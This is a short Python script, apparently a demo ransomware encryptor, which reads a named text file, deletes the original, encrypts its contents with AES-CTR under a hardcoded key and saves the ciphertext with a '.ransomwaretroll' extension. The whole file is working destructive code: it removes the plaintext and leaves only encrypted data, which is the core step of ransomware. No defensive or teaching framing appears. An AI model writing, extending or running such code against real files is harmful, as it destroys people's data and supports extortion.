import os
import pyaes

file_name = "original-file.txt"
file = open(file_name, 'rb')
file_data = file.read()
file.close()

os.remove(file_name)

key = b"Aop#Ajk12Rg8QFXn"
aes = pyaes.AESModeOfOperationCTR(key)

crypto_data = aes.encrypt(file_data)

encrypted_file = file_name + ".ransomwaretroll"
encrypted_file = open(f'{encrypted_file}', 'wb')
encrypted_file.write(crypto_data)
encrypted_file.close()
